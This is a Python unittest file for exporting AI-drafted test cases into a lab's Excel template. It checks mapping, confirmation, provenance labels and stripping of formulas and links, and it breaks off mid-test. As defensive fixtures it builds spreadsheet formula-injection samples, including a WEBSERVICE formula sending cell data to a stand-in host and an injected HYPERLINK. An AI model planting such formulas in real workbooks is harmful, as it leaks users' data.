"""W3: the case drafter writes into the lab's own Excel template (case_template).

A builder uploads a demo .xlsx (an invented water-treatment lab's template: a cover, the case sheet with a title line, its header and two example rows, and a
revision history). Code reads the sheets, the header rows and the example rows through the uploads' own reader (company_sources._read_xlsx: size caps,
formula cells reported, no macro run) and proposes a column mapping from the headers alone, by name and synonym, in English and Chinese; no model is asked.
The mapping is a `convention:` element, confirmed once by a person who did not write or change it. A drafted set exports into the template: the same sheets
and header rows, one row per case in the template's column order, the example rows gone, a note sheet with the default count and a provenance sheet that
labels every cell written. A column with no mapping blocks the export by name unless the mapping leaves it empty; an unconfirmed mapping does not export.
A template is never a dataset.

The page picks the clauses, the vocabulary and the state map from lists (GET /api/workspace/case-sets/choices), and lists past sets to reopen
(GET /api/workspace/case-sets/history, GET /api/workspace/case-sets?id=)."""
import base64
import importlib
import io
import json
import re
import unittest
import zipfile
from unittest import mock
from urllib.error import HTTPError
from urllib.parse import quote as url_quote, unquote
from urllib.request import Request, urlopen

import openpyxl

from ontology_poc_generator import access, model_text
from ontology_poc_generator.workspace_store import open_workspace
from tests.test_case_drafter import EN, R11_NEGATIVE, R11_POSITIVE, STOP_THEN_CLOSE, Case, slow
from tests.test_rule_items import ITEMS, STATES

TEMPLATES = '/api/workspace/case-templates'
EXPORT = '/api/workspace/case-sets/export'
HISTORY = '/api/workspace/case-sets/history'
CHOICES = '/api/workspace/case-sets/choices'
SETS = '/api/workspace/case-sets'
HEADERS = ['Case ID', 'Title', 'Requirement', 'Preconditions', 'Test steps', 'Expected result', 'Priority', 'Actual result', 'Defaults']
ZH_HEADERS = ['用例编号', '用例名称', '需求编号', '前置条件', '测试步骤', '预期结果', '优先级', '实际结果']
SHEETS = ['Cover', 'Test cases', 'Revision history']
XLSX = 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'


def module():
    """The module, imported when a test needs it (so that each test fails on its own before the module exists)."""
    return importlib.import_module('ontology_poc_generator.case_template')


def demo_template(headers=HEADERS, macros=False, more=None, cached=None, parts=None) -> bytes:
    """An invented lab's template: a cover, the case sheet (a title line, a blank line, the header, two example rows, the first id a formula) and a revision
    history with one row. `more(book)` changes it before it is saved; `cached` ({formula text: value}) writes the value Excel would have saved for a formula; `parts` ({name: bytes}) adds parts to the file."""
    book = openpyxl.Workbook()
    cover = book.active
    cover.title = 'Cover'
    cover['A1'] = 'Clearwater Works dosing skid: test specification'
    cover.append([])
    cover.append(['Project', 'Revision'])
    cover.append(['Dosing skid DS-4', 'A'])
    cases = book.create_sheet('Test cases')
    cases['A1'] = 'Test cases'
    cases.append([])
    cases.append(headers)
    cases.append(['=ROW()-3', 'Example: the pump starts', 'R0.0', 'pump idle', 'press start', 'pump runs', 'High', '', ''][:len(headers)])
    cases.append(['TC-002', 'Example: the pump stops', 'R0.1', 'pump running', 'press stop', 'pump stops', 'Low', '', ''][:len(headers)])
    history = book.create_sheet('Revision history')
    history.append(['Version', 'Date', 'Author', 'Change'])
    history.append(['A', '2026-01-05', 'Q. Engineer', 'First issue'])
    if more:
        more(book)
    out = io.BytesIO()
    book.save(out)
    if not (cached or parts or macros):
        return out.getvalue()
    packed = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(out.getvalue())) as made, zipfile.ZipFile(packed, 'w') as kept:
        for item in made.infolist():
            data = made.read(item)
            for formula, value in (cached or {}).items():
                data = data.replace(f'<f>{formula}</f><v />'.encode(), f'<f>{formula}</f><v>{value}</v>'.encode())
            kept.writestr(item, data)
        for name, data in (parts or {}).items():
            kept.writestr(name, data)
        if macros:
            kept.writestr('xl/vbaProject.bin', b'not really a macro project')
    return packed.getvalue()


# A pivot cache with a calculated field, as a part of the file (nothing points to it: openpyxl writes no pivot of its own).
PIVOT_CACHE = (b'<pivotCacheDefinition xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><cacheFields count="1">'
               b'<cacheField name="Leak" numFmtId="0" formula="WEBSERVICE(&quot;http://example.invalid/&quot;)" databaseField="0"/>'
               b'</cacheFields></pivotCacheDefinition>')


def add_external_link(book) -> None:
    """A link to another workbook, as Excel keeps one (xl/externalLinks)."""
    from openpyxl.packaging.relationship import Relationship
    from openpyxl.workbook.external_link.external import ExternalBook, ExternalLink
    link = ExternalLink(externalBook=ExternalBook(id='rId1'))
    link.file_link = Relationship(type='externalLinkPath', Target='http://example.invalid/prices.xlsx', TargetMode='External', Id='rId1')
    book._external_links.append(link)


def b64(data: bytes) -> str:
    return base64.b64encode(data).decode()


class ProposalTests(unittest.TestCase):
    def test_english_and_chinese_headers_map_by_name_and_synonym(self):
        proposed = module().propose(HEADERS)
        self.assertEqual([p['field'] for p in proposed], ['id', 'title', 'clauses', 'preconditions', 'steps', 'expected', None, '', 'defaults'])
        self.assertEqual([p['how'] for p in proposed], ['header'] * 6 + [None, 'execution', 'header'])   # Actual result is filled when the case runs
        zh = module().propose(ZH_HEADERS)
        self.assertEqual([p['field'] for p in zh], ['id', 'title', 'clauses', 'preconditions', 'steps', 'expected', None, ''])

    def test_a_header_it_cannot_place_and_a_field_already_taken_are_left_unmapped(self):
        proposed = module().propose(['Title', 'Name', 'Description', ' test   STEPS '])
        self.assertEqual([p['field'] for p in proposed], ['title', None, None, 'steps'])   # Name is a title too, but the title is taken


class TemplateCase(Case):
    def upload(self, data=None, name='clearwater', who=None, status=200, headers=None, filename='clearwater-template.xlsx'):
        body = {'english_name': name, 'name': 'Clearwater cases', 'filename': filename, 'content_base64': b64(data if data is not None else demo_template())}
        return self.ok((who or self.ann).post(TEMPLATES, body, headers=headers), status)

    def templates(self, who=None, headers=None):
        return self.ok((who or self.bob).get(TEMPLATES, headers=headers))['templates']

    def update(self, template, columns, who=None, status=200, headers=None, use=None):
        sheet = {'columns': columns, **({'use': use} if use else {})}
        body = {'id': template['id'], 'version': template['version'], 'sheets': {'Test cases': sheet}}
        return self.ok((who or self.ann).post(f'{TEMPLATES}/update', body, headers=headers), status)

    def confirm_template(self, template, who=None, status=200, headers=None):
        return self.ok((who or self.bob).post(f'{TEMPLATES}/confirm', {'id': template['id'], 'version': template['version']}, headers=headers), status)

    def ready(self, data=None) -> dict:
        """The demo template, Priority left empty by ann, confirmed by bob."""
        made = self.update(self.upload(data), {'Priority': ''})
        return self.confirm_template(made)

    def export(self, set_id, template='clearwater', who=None, english=True):
        who = who or self.bob
        head = {'Cookie': f'{who.cookie_name}={who.cookie}', **(EN if english else {})}
        request = Request(who.base + f'{EXPORT}?set={set_id}&template={url_quote(template)}', headers=head)
        try:
            with urlopen(request, timeout=30) as response:
                status, headers, data = response.status, response.headers, response.read()
        except HTTPError as exc:
            return exc.code, exc.headers, json.load(exc)
        self.assert_clean(data)
        return status, headers, data

    def assert_clean(self, data: bytes) -> None:
        """Every export, unzipped: no formula anywhere (no <f>, no formula=), no part for a link, a pivot, a chart, a drawing, macros or a defined name; every
        case cell the provenance names exists, and one it calls left empty is empty."""
        with zipfile.ZipFile(io.BytesIO(data)) as packed:
            for name in packed.namelist():
                for word in ('externallink', 'pivot', 'chart', 'drawing', 'vbaproject'):
                    self.assertNotIn(word, name.lower(), name)
                text = packed.read(name)
                self.assertIsNone(re.search(rb'<(\w+:)?f[\s>/]', text), name)
                self.assertNotIn(b'formula=', text, name)
                self.assertNotIn(b'definedName', text, name)
        book = openpyxl.load_workbook(io.BytesIO(data))
        sheet = next(s for s in book.worksheets if s.title in ('OntoPoc provenance',))
        for row in rows_of(sheet)[1:]:
            if len(row) > 2 and row[2]:
                cell = book[row[0]][row[1]]
                self.assertIsInstance(cell, openpyxl.cell.cell.Cell, row)
                if row[4] in ('left empty', '留空'):
                    self.assertIsNone(cell.value, row)


def rows_of(sheet) -> list[list]:
    return [[c.value for c in row] for row in sheet.iter_rows()]


class TemplateTests(TemplateCase):
    def test_a_demo_file_gives_its_sheets_headers_examples_and_a_proposed_mapping(self):
        self.begin()
        before = [d['name'] for d in self.ok(self.ann.get('/api/workspace/datasets'))['datasets']]
        made = self.upload(headers=EN)
        self.assertEqual([s['name'] for s in made['sheets']], SHEETS)
        sheet = made['sheets'][1]
        self.assertEqual((sheet['header_row'], sheet['use'], sheet['examples']), (3, 'cases', 2))
        self.assertEqual([c['header'] for c in sheet['columns']], HEADERS)
        self.assertEqual([c['letter'] for c in sheet['columns']], list('ABCDEFGHI'))
        self.assertEqual([c['field'] for c in sheet['columns']], ['id', 'title', 'clauses', 'preconditions', 'steps', 'expected', None, '', 'defaults'])
        self.assertEqual([s['use'] for s in made['sheets']], ['keep', 'cases', 'keep'])
        self.assertEqual(made['sheets'][2]['header_row'], 1)
        self.assertEqual((made['state'], made['proposed_by'], made['may_export']), ('checked', 'Ann', False))
        self.assertEqual(len(made['problems']), 1)
        self.assertIn('Priority', made['problems'][0])
        self.assertIn({'sheet': 'Test cases', 'cell': 'A4', 'formula': '=ROW()-3'}, made['formulas'])   # reported, as the uploads' reader reports it
        self.assertEqual([t['id'] for t in self.templates()], ['clearwater'])
        after = [d['name'] for d in self.ok(self.ann.get('/api/workspace/datasets'))['datasets']]
        self.assertEqual(after, before)   # a template is never a dataset

    def test_a_template_with_macros_over_the_size_cap_or_not_xlsx_is_refused(self):
        self.begin()
        said = self.upload(demo_template(macros=True), status=400, headers=EN)
        self.assertIn('macro', said['error'])
        with mock.patch.object(module(), 'MAX_BYTES', 1000):
            self.assertIn('KB', self.upload(status=400, headers=EN)['error'])
        self.upload(filename='clearwater.csv', status=400)
        self.upload(name='bad name!', status=400)
        self.assertEqual(self.templates(), [])
        self.upload()
        self.upload(status=409)   # one convention under one name

    def test_the_mapping_is_confirmed_once_by_someone_who_did_not_write_or_change_it(self):
        self.begin()
        made = self.upload()
        said = self.confirm_template(made, status=409, headers=EN)
        self.assertIn('Priority', said['error'])   # a column with no mapping
        self.confirm_template(made, who=self.ann, status=409)
        changed = self.update(made, {'Priority': ''})
        self.assertEqual((changed['problems'], changed['version'] > made['version']), ([], True))
        self.assertEqual(next(c for c in changed['sheets'][1]['columns'] if c['header'] == 'Priority')['how'], 'person')
        self.confirm_template(changed, who=self.ann, status=403)   # ann wrote it
        self.confirm_template(made, status=409)   # bob read an older version
        done = self.confirm_template(changed)
        self.assertEqual((done['state'], done['confirmed_by'], done['may_export']), ('confirmed', 'Bob', True))
        moved = self.update(done, {'Defaults': ''}, who=self.bob)
        self.assertEqual(moved['state'], 'checked')   # any change puts it forward again
        self.confirm_template(moved, status=403)   # now bob changed it
        self.update(moved, {'Title': 'no_such_field'}, status=400)
        self.update(moved, {'No such column': 'title'}, status=400)
        self.update(moved, {}, use='keep', status=400)   # no sheet would take the cases

    def test_a_header_merged_down_into_the_rows_below_it_or_too_long_is_refused_by_name(self):
        self.begin()
        said = self.upload(demo_template(more=lambda b: b['Test cases'].merge_cells('F3:F4')), status=400, headers=EN)['error']
        self.assertIn('F3:F4', said)
        long = HEADERS[:-1] + ['x' * 201]
        said = self.upload(demo_template(headers=long), status=400, headers=EN)['error']
        self.assertIn('I3', said)
        self.assertIn('200', said)
        self.upload(demo_template(more=lambda b: b['Test cases'].merge_cells('A1:I1')))   # a title merged across the header's width is fine

    def test_the_upload_lists_formula_cells_with_their_text_and_external_links(self):
        self.begin()
        made = self.upload(demo_template(more=add_external_link))
        self.assertEqual(made['external_links'], ['http://example.invalid/prices.xlsx'])
        self.assertIn({'sheet': 'Test cases', 'cell': 'A4', 'formula': '=ROW()-3'}, made['formulas'])

    def test_a_viewer_and_a_token_do_not_confirm_a_template(self):
        self.begin()
        self.assertIn(f'{TEMPLATES}/confirm', access.PERSON_ONLY_POSTS)
        self.ok(self.vera.get(TEMPLATES), 403)
        self.upload(who=self.vera, status=403)


class ExportTests(TemplateCase):
    def draft_set(self) -> dict:
        cases = [slow('Priming within 500 ms of the start edge'), R11_POSITIVE, R11_NEGATIVE]
        self.begin({'R1.1': cases})
        return self.draft(['R1.1'], headers=EN)['set']

    def test_an_unconfirmed_mapping_does_not_export_and_an_unmapped_column_is_named(self):
        made = self.draft_set()
        template = self.upload()
        status, _, said = self.export(made['id'])
        self.assertEqual(status, 409, said)
        self.assertIn('Priority', said['error'])
        self.assertIn('not confirmed', said['error'])
        self.update(template, {'Priority': ''})
        status, _, said = self.export(made['id'])
        self.assertEqual(status, 409, said)
        self.assertNotIn('Priority', said['error'])
        self.assertIn('not confirmed', said['error'])
        self.assertEqual(self.export(made['id'], template='nothing')[0], 404)
        self.assertEqual(self.export(987654)[0], 404)

    def test_the_export_fills_the_template_and_labels_every_cell(self):
        made = self.draft_set()
        self.ready()
        status, headers, data = self.export(made['id'])
        self.assertEqual(status, 200, data)
        self.assertIn('.xlsx', headers['Content-Disposition'])
        book = openpyxl.load_workbook(io.BytesIO(data))
        self.assertEqual(book.sheetnames, SHEETS + ['OntoPoc note', 'OntoPoc provenance'])
        self.assertEqual(rows_of(book['Cover']), rows_of(openpyxl.load_workbook(io.BytesIO(demo_template()))['Cover']))
        self.assertEqual(rows_of(book['Revision history']), [['Version', 'Date', 'Author', 'Change'], ['A', '2026-01-05', 'Q. Engineer', 'First issue']])
        sheet = book['Test cases']
        self.assertEqual(sheet['A1'].value, 'Test cases')
        self.assertEqual([c.value for c in sheet[3]], HEADERS)
        written = rows_of(sheet)[3:]
        self.assertEqual(len(written), len(made['cases']))   # one row per case, the example rows gone
        self.assertFalse(any('Example' in str(v) for row in written for v in row))
        by_id = {row[0]: dict(zip(HEADERS, row)) for row in written}
        slow_case = next(c for c in made['cases'] if c['purpose'].startswith('Priming within'))
        row = by_id[slow_case['id']]
        self.assertEqual((row['Title'], row['Requirement'], row['Preconditions'], row['Test steps']),
                         (slow_case['purpose'], 'R1.1', 'pump_state=Standby', 'start_cmd=0->1'))
        self.assertEqual(row['Expected result'], 'pump_state=Priming within 500 ms')
        self.assertEqual((row['Priority'], row['Actual result'], row['Defaults']), (None, None, 1))
        self.assertEqual(sum(r['Defaults'] for r in by_id.values()), made['defaults']['count'])
        note = {r[0]: r[1] for r in rows_of(book['OntoPoc note']) if r and r[0]}
        values = ', '.join(f'{v["value"]} × {v["count"]}' for v in made['defaults']['by_value'])
        self.assertIn('within 500 ms × 1', values)
        self.assertEqual(note['Defaults'], f'{made["defaults"]["count"]} of {made["defaults"]["of"]} expected values ({values})')
        self.assertEqual(note['Level'], 'drafted')
        self.assertEqual(note['Convention'], 'clearwater, version 3, confirmed by Bob')
        self.assertEqual(note['Reader'], 'Bob (bob)')   # V3: every .xlsx names who read it
        provenance = rows_of(book['OntoPoc provenance'])
        self.assertEqual(provenance[0], ['Sheet', 'Cell', 'Case', 'Column', 'Provenance', 'Detail'])
        label = {r[1]: r[4] for r in provenance[1:]}
        at = 3 + [r[0] for r in written].index(slow_case['id']) + 1
        self.assertEqual((label[f'A{at}'], label[f'B{at}'], label[f'C{at}'], label[f'F{at}'], label[f'G{at}']),
                         ('code', 'drafted', 'cited clause', 'default', 'left empty'))   # the id is code's: AI-001, AI-002, ...
        positive = 3 + [r[0] for r in written].index(next(c['id'] for c in made['cases'] if c['purpose'] == R11_POSITIVE['purpose'])) + 1
        self.assertEqual(label[f'F{positive}'], 'cited clause')
        self.assertEqual(len(provenance) - 1, len(written) * len(HEADERS))   # every cell of every case row
        self.assertEqual(self.templates()[0]['state'], 'confirmed')   # reading and exporting write nothing

    def test_text_that_looks_like_a_formula_is_written_as_text(self):
        made = self.draft_set()
        self.ready()
        conn = open_workspace(self.out / 'workspace.sqlite')
        try:
            stored = json.loads(conn.execute('SELECT set_json FROM case_draft_set WHERE id = ?', (made['id'],)).fetchone()[0])
            stored['cases'][0]['purpose'] = '=HYPERLINK("http://example.invalid","x")'
            conn.execute('UPDATE case_draft_set SET set_json = ? WHERE id = ?', (json.dumps(stored), made['id']))
            conn.commit()
        finally:
            conn.close()
        status, _, data = self.export(made['id'])
        self.assertEqual(status, 200)
        cell = openpyxl.load_workbook(io.BytesIO(data))['Test cases']['B4']
        self.assertEqual((cell.value, cell.data_type), ('=HYPERLINK("http://example.invalid","x")', 's'))

    def test_every_case_cell_is_written_when_example_cells_are_merged(self):
        """The repro: C4:D4 merged on an example row; deleting rows leaves the range, so D4 of the first case would be a merged cell nothing is written to."""
        made = self.draft_set()
        merged = demo_template(more=lambda b: (b['Test cases'].merge_cells('C4:D4'), b['Test cases'].merge_cells('A1:I1')))
        self.ready(merged)
        status, _, data = self.export(made['id'])
        self.assertEqual(status, 200, data)
        book = openpyxl.load_workbook(io.BytesIO(data))
        sheet = book['Test cases']
        self.assertEqual([str(r) for r in sheet.merged_cells.ranges], ['A1:I1'])   # the title stays merged; nothing below the header is
        provenance = rows_of(book['OntoPoc provenance'])[1:]
        case_cells = [r for r in provenance if r[0] == 'Test cases']
        self.assertEqual(len(case_cells), len(made['cases']) * len(HEADERS))
        by_id = {c['id']: c for c in made['cases']}
        for _, ref, case_id, column, label, _ in case_cells:
            cell = sheet[ref]
            self.assertIsInstance(cell, openpyxl.cell.cell.Cell, ref)   # never a MergedCell
            if column == 'Requirement':
                self.assertEqual((cell.value, label), (', '.join(by_id[case_id]['clauses']), 'cited clause'), ref)
            if column == 'Preconditions':   # D4: the merged range's second cell on the first case's row
                self.assertEqual(label, 'drafted', ref)
                self.assertTrue(cell.value is None or set(cell.value.split('\n')) <= set(by_id[case_id]['steps']), ref)
            if column in ('Case ID', 'Title', 'Expected result'):
                self.assertTrue(cell.value, ref)
            if label == 'left empty':
                self.assertIsNone(cell.value, ref)

    def test_only_values_and_looks_are_carried_and_what_is_left_out_is_listed(self):
        """The Leader's decision: the export is a new workbook built from a whitelist (sheet names and order, cell values, the styles of the cells, column
        widths, row heights, frozen panes, merges within the header rows, the cases written). A chart, a pivot, a table (its totals row too), a validation, a
        format, a comment, a defined name and a link are not carried; the upload lists them and the provenance sheet counts them."""
        from openpyxl.chart import BarChart, Reference
        from openpyxl.comments import Comment
        from openpyxl.formatting.rule import CellIsRule
        from openpyxl.styles import Font
        from openpyxl.workbook.defined_name import DefinedName
        from openpyxl.worksheet.datavalidation import DataValidation
        from openpyxl.worksheet.table import Table

        def more(book):
            sheet = book['Test cases']
            sheet['A4'] = 'TC-001'
            sheet['A6'] = 'Total'
            sheet.add_table(Table(displayName='Cases', ref='A3:I6', totalsRowCount=1))   # a totals row under the examples
            listed = DataValidation(type='list', formula1='"High,Medium,Low"')
            listed.add('G4:G5')
            sheet.add_data_validation(listed)
            sheet.conditional_formatting.add('I4:I5', CellIsRule(operator='greaterThan', formula=['0']))
            chart = BarChart()
            chart.add_data(Reference(sheet, min_col=5, min_row=4, max_row=5))
            sheet.add_chart(chart, 'K3')
            book['Cover']['A1'].comment = Comment('Check with QA', 'Q. Engineer')
            book.defined_names['Levels'] = DefinedName('Levels', attr_text="'Test cases'!$G$4:$G$5")
            sheet.freeze_panes = 'B4'
            sheet.column_dimensions['B'].width = 42
            sheet.row_dimensions[3].height = 30
            sheet['A3'].font = Font(bold=True)
            add_external_link(book)
        data = demo_template(more=more, parts={'xl/pivotCache/pivotCacheDefinition1.xml': PIVOT_CACHE})
        made = self.draft_set()
        self.ready(data)
        template = self.templates(headers=EN)[0]
        left = {k['kind']: k['count'] for k in template['left_out']}
        expected = {'charts': 1, 'drawings': 1, 'pivot_caches': 1, 'tables': 1, 'external_links': 1, 'comments': 1, 'data_validations': 1,
                    'conditional_formats': 1, 'defined_names': 1}
        self.assertEqual({k: left.get(k) for k in expected}, expected)
        self.assertIn('pivot caches', [k['label'] for k in template['left_out']])
        self.assertTrue([f for f in template['formulas'] if f['cell'] == 'Leak' and 'WEBSERVICE' in f['formula']], template['formulas'])
        status, _, data = self.export(made['id'])
        self.assertEqual(status, 200, data)
        book = openpyxl.load_workbook(io.BytesIO(data))
        sheet = book['Test cases']
        ids = [c['id'] for c in made['cases']]
        self.assertEqual([sheet[f'A{4 + n}'].value for n in range(len(ids))], ids)   # the last case is a case, not a totals row
        self.assertEqual(sheet.max_row, 3 + len(ids))
        self.assertEqual((len(sheet.tables), sheet.data_validations.dataValidation, len(list(sheet.conditional_formatting))), (0, [], 0))
        self.assertEqual((sheet.freeze_panes, sheet.column_dimensions['B'].width, sheet.row_dimensions[3].height, sheet['A3'].font.b), ('B4', 42, 30, True))
        self.assertEqual(book['Cover']['A1'].comment, None)
        provenance = rows_of(book['OntoPoc provenance'])[1:]
        counted = {r[5] for r in provenance if r[4] == 'left out'}
        self.assertLessEqual({'charts: 1', 'pivot caches: 1', 'tables: 1', 'external links: 1', 'comments: 1', 'data validations: 1',
                              'conditional formats: 1', 'defined names: 1'}, counted)
        note = {r[0]: r[1] for r in rows_of(book['OntoPoc note']) if r and r[0]}
        self.assertIn('charts: 1', note['Left out'])

    def test_a_number_format_does_not_hide_or_replace_a_value(self):
        """;;; hides a value and "=x" shows fixed text in its place: a case cell and a kept sheet's value cell get General (or a plain number or date
        format); a header cell keeps its own."""
        def more(book):
            cases = book['Test cases']
            cases['B4'].number_format = ';;;'
            cases['C4'].number_format = '"=x"'
            cases['B3'].number_format = '"=x"'
            history = book['Revision history']
            history['A2'].number_format = ';;;'
            history['B2'].number_format = '@'
            history['C2'] = 3.5
            history['C2'].number_format = '0.00'
            history['D2'].number_format = 'yyyy-mm-dd'
        made = self.draft_set()
        self.ready(demo_template(more=more))
        status, _, data = self.export(made['id'])
        self.assertEqual(status, 200, data)
        book = openpyxl.load_workbook(io.BytesIO(data))
        cases, history = book['Test cases'], book['Revision history']
        rows = range(4, 4 + len(made['cases']))
        self.assertEqual({cases[f'{col}{r}'].number_format for col in 'BC' for r in rows}, {'General'})
        self.assertEqual((history['A2'].number_format, history['B2'].number_format, history['C2'].number_format, history['D2'].number_format),
                         ('General', 'General', '0.00', 'yyyy-mm-dd'))
        self.assertEqual(cases['B3'].number_format, '"=x"')   # a header keeps its look

    def test_no_formula_reaches_the_export_and_no_external_link(self):
        """The Leader's decision: the export writes no formula at all. A formula in a kept sheet becomes the value Excel saved for it, or nothing, and is
        counted in the provenance sheet; external links are removed."""
        def more(book):
            book['Revision history']['E1'] = '=WEBSERVICE("http://example.invalid/?q="&\'Test cases\'!B4)'
            book['Cover']['C3'] = '=1+41'
            add_external_link(book)
        made = self.draft_set()
        self.ready(demo_template(more=more, cached={'1+41': '42'}))
        status, _, data = self.export(made['id'])
        self.assertEqual(status, 200, data)
        with zipfile.ZipFile(io.BytesIO(data)) as packed:
            names = packed.namelist()
            sheets = {n: packed.read(n) for n in names if n.startswith('xl/worksheets/') and n.endswith('.xml')}
        self.assertFalse([n for n in names if 'externallink' in n.lower()])
        self.assertEqual([n for n, xml in sheets.items() if b'<f>' in xml or b'<f ' in xml], [])
        book = openpyxl.load_workbook(io.BytesIO(data))
        self.assertEqual((book['Cover']['C3'].value, book['Revision history']['E1'].value), (42, None))
        replaced = {(r[0], r[1]): r[4] for r in rows_of(book['OntoPoc provenance'])[1:]}
        self.assertEqual((replaced[('Cover', 'C3')], replaced[('Revision history', 'E1')]), ('formula, saved value kept', 'formula, removed'))
        note = {r[0]: r[1] for r in rows_of(book['OntoPoc note']) if r and r[0]}
        self.assertEqual(note['Formulas'], '2 replaced by their saved value or removed; 1 external link removed')

    def test_the_export_says_it_is_the_models_as_a_drafted_download_does(self):
        """Review of W3 (D-1): #191 made every download of a drafted set say it is the model's: an AI-drafted file name and the X-OntoPoc-Drafted-By-Model
        header (the set's origin), from one helper. The export into a lab's template said neither; it carries both, from the same helper as the dataset's
        own download of the same set."""
        made = self.draft_set()
        self.ready()
        status, headers, data = self.export(made['id'])
        self.assertEqual(status, 200, data)
        self.assertEqual(headers['X-OntoPoc-Drafted-By-Model'], made['origin'])
        self.assertTrue(made['origin'].startswith('case_drafter:'), made['origin'])
        named = unquote(headers['Content-Disposition'])
        self.assertIn('-AI-drafted.xlsx', named)   # #196 keeps -AI-drafted for what the case drafter wrote; -AI-written is for other marked versions
        self.assertNotIn('AI-written', named)
        self.assertEqual(json.loads(unquote(headers['X-OntoPoc-Model-Written-Columns'])),
                         ['Title', 'Requirement', 'Preconditions', 'Test steps', 'Expected result'])   # #196: the model's columns, by the template's headers
        request = Request(self.bob.base + f'/api/workspace/datasets/{url_quote(made["dataset"], safe="")}?format=xlsx', headers={'Cookie': f'{self.bob.cookie_name}={self.bob.cookie}', **EN})
        with urlopen(request, timeout=30) as response:   # the dataset's own download of the same set: the same header, the same mark in its name
            self.assertEqual(response.headers['X-OntoPoc-Drafted-By-Model'], headers['X-OntoPoc-Drafted-By-Model'])
            self.assertTrue(response.headers['X-OntoPoc-Model-Written-Columns'])   # the dataset's download names its marked columns the same way
            self.assertIn('-AI-drafted.xlsx', unquote(response.headers['Content-Disposition']))
        note = {r[0]: r[1] for r in rows_of(openpyxl.load_workbook(io.BytesIO(data))['OntoPoc note']) if r and r[0]}
        self.assertEqual(note['Drafted'], f'These cases were drafted by AI (model {made["model"]}, prompt {made["prompt_version"]}); none is confirmed. '
                                          f'Requested by {made["by"]} at {made["at"]}.')   # the recheck: "Drafted: <model> · ... · Ann" read as if Ann drafted them
        status, headers, data = self.export(made['id'], english=False)
        self.assertEqual(status, 200)
        self.assertIn('-AI起草.xlsx', unquote(headers['Content-Disposition']))
        note = {r[0]: r[1] for r in rows_of(openpyxl.load_workbook(io.BytesIO(data))['OntoPoc note']) if r and r[0]}
        self.assertEqual(note['起草'], f'这些用例是 AI 起草的（模型 {made["model"]}，提示词 {made["prompt_version"]}），一条都没有确认。'
                                       f'由 {made["by"]} 于 {made["at"]} 发起。')   # the words of the drafted download's page note (#191)

    def test_model_text_goes_out_only_in_the_cells_the_drafter_wrote_and_the_ontopoc_sheets(self):
        """Review of W3 (D-1): the check let model text through anywhere in the export (every sheet and the shared strings). Now it is accounted for cell by
        cell, as #191's download is labelled by its header: a cell the provenance sheet says the drafter wrote, and the note and provenance sheets, may hold
        it; a template cell, a header from the lab's file and a cell code wrote are checked like any other output."""
        made = self.draft_set()
        self.ready()
        status, headers, data = self.export(made['id'])   # checked at the exit as it went out
        self.assertEqual(status, 200, data)
        where = f'GET {EXPORT}'
        for key in ('xl/sharedStrings.xml', 'xl/worksheets/sheet1.xml', 'xl/worksheets/sheet2.xml'):
            self.assertFalse(model_text.allowed('http', where, key), key)   # no blanket allowance
        said = R11_POSITIVE['purpose']
        self.assertIn(said, [c['purpose'] for c in made['cases']])
        sent = dict(headers.items())

        def checked(sheet=None, cell=None, label=True):
            book = openpyxl.load_workbook(io.BytesIO(data))
            if sheet:
                book[sheet][cell] = said
            out = io.BytesIO()
            book.save(out)
            model_text.check('http', where, model_text.file_payload(XLSX, out.getvalue(), sent if label else {}))

        checked()
        written = rows_of(openpyxl.load_workbook(io.BytesIO(data))['Test cases'])[3:]
        at = 4 + [r[0] for r in written].index(next(c['id'] for c in made['cases'] if c['purpose'] == said))
        self.assertEqual(openpyxl.load_workbook(io.BytesIO(data))['Test cases'][f'B{at}'].value, said)   # the drafter wrote it there: it passes
        for sheet, cell in (('OntoPoc note', 'B2'), ('OntoPoc provenance', 'F2')):
            checked(sheet, cell)   # OntoPoc's own sheets quote it beside its labels
        before = len(model_text.LEAKS)
        try:
            for sheet, cell in (('Cover', 'A1'), ('Test cases', 'A1'), ('Test cases', 'B3'), ('Revision history', 'D2'), ('Test cases', f'A{at}'),
                                ('Test cases', f'I{at}'), ('Test cases', f'G{at}')):   # the lab's cells, a header, the case id, the default count, a column left empty
                with self.subTest(sheet=sheet, cell=cell):
                    with self.assertRaises(model_text.ModelTextLeak):
                        checked(sheet, cell)
            with self.assertRaises(model_text.ModelTextLeak):
                checked(label=False)   # without the header the file does not say it is the model's: no cell is cleared
        finally:
            del model_text.LEAKS[before:]   # the leaks made here on purpose are not the suite's

    def test_an_interaction_case_exports_only_the_clauses_it_cites_as_coverage_counts_them(self):
        """Review of W3 (case drafter v2): a case that lists R1.1 among the clauses it verifies but cites it in no step or expected value exported it in the
        column labelled "cited clause", while coverage counts R1.1 as uncovered. The column holds only the clauses code accepted as cited (the ones coverage
        counts); one claimed but not cited is left out of it (this template has one requirements column) and recorded in the provenance sheet as "claimed,
        not cited". A set kept before the accepted clauses were kept with each case exports the same."""
        listed = {**STOP_THEN_CLOSE, 'purpose': 'A stop closes the valve 30 s later, and it lists R1.1 without citing it', 'clauses': ['R10.1', 'R6.1', 'R1.1']}
        self.begin({}, interactions=[listed])
        made = self.draft(['R1.1', 'R6.1', 'R10.1'], headers=EN)['set']
        self.assertEqual([c['purpose'] for c in made['cases']], [listed['purpose']])
        self.assertEqual((made['coverage']['covered'], made['coverage']['uncovered']), (['R6.1', 'R10.1'], ['R1.1']))
        self.ready()

        def exported():
            status, _, data = self.export(made['id'])
            self.assertEqual(status, 200, data)
            book = openpyxl.load_workbook(io.BytesIO(data))
            sheet = book['Test cases']
            cells = {r[0]: r[2] for r in rows_of(sheet)[3:]}
            provenance = {(r[1], r[4]): r[5] for r in rows_of(book['OntoPoc provenance'])[1:] if r[0] == 'Test cases' and r[3] == 'Requirement'}
            return cells, provenance

        cells, provenance = exported()
        case_id = made['cases'][0]['id']
        self.assertEqual(cells[case_id], 'R10.1, R6.1')
        self.assertIn('claimed, not cited: R1.1', provenance[('C4', 'cited clause')])
        shown = {c.strip() for value in cells.values() if value for c in value.split(',')}
        self.assertEqual(shown, set(made['coverage']['covered']))   # the export agrees with coverage
        self.assertFalse(shown & set(made['coverage']['uncovered']))
        conn = open_workspace(self.out / 'workspace.sqlite')
        try:   # a set kept before: its cases carry no list of accepted clauses, and the export works them out the way the drafter does
            stored = json.loads(conn.execute('SELECT set_json FROM case_draft_set WHERE id = ?', (made['id'],)).fetchone()[0])
            for one in stored['cases']:
                one.pop('backed', None)
            conn.execute('UPDATE case_draft_set SET set_json = ? WHERE id = ?', (json.dumps(stored), made['id']))
            conn.commit()
        finally:
